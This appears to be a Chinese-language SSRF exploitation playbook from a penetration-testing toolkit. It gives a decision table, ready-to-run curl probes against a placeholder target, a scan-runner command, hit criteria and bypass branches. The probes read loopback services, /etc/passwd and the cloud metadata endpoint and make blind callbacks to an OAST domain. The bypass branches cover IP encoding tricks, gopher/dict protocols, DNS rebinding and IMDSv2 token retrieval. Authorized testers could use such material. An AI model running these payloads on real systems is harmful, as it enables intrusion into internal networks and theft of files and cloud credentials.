## 决策表

| 回显形态 | 判定方式 | 下一步 |
| --- | --- | --- |
| 全回显 | 响应里出现目标内容 | 直接读内网页面 / 文件 / 元数据 |
| 半盲 | 只有状态码或长度差 | 用长度或状态做布尔位，逐字节探 |
| 全盲 | 无差异 | OAST 回连 + 时间差；再试协议外带 |
| 二手 | 结果被二次渲染（PDF/截图/转码） | 找可读取的渲染产物或注入点 |

## 最小可执行串

```json
[
  { "name": "ssrf-self",   "cmd": "curl -sS -o /dev/null -w '%{http_code} %{size_download}' 'TARGET/ENDPOINT?PARAM=http://127.0.0.1/'", "expect": "200", "why": "回环可达基线" },
  { "name": "ssrf-oast",   "cmd": "curl -sS -o /dev/null -w '%{http_code}' 'TARGET/ENDPOINT?PARAM=http://OAST_DOMAIN/x'", "expect": "200", "why": "盲 SSRF 回连" },
  { "name": "ssrf-file",   "cmd": "curl -sS 'TARGET/ENDPOINT?PARAM=file:///etc/passwd'", "expect": "root:x:0", "why": "文件协议" },
  { "name": "ssrf-meta",   "cmd": "curl -sS 'TARGET/ENDPOINT?PARAM=http://169.254.169.254/latest/meta-data/'", "expect": "ami|instance", "why": "云元数据" }
]
```

```bash
node tools/scan-runner.mjs --file scan.json --target TARGET --rate 1
```

## 判据

- `hit`：回显内容来自内网服务 / 文件 / 元数据，且换一个内部地址结果不同
- 盲 SSRF：`OAST_DOMAIN` 收到带目标的回连；DNS 与 HTTP 任一路即可
- 假点：应用自己先抓取再校验跳转、或只做了字符串匹配 —— 记录过滤规则
- 只证明"能发 DNS"不等于能读内网，影响面分开写

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| 127.0.0.1 被拦 | 换写法：十进制/八进制/IPv6/短域名/重定向（见 `bypass.md`） |
| 只允许 http(s) | 试 `file:`/`gopher:`/`dict:`；PHP curl 常见可 gopher |
| 有出网白名单 | 用目标自身域名做重定向中转，或 DNS 重绑定 |
| 元数据 403 | AWS 试 IMDSv2（PUT 取 token）；Azure/GCP 加对应 Header |
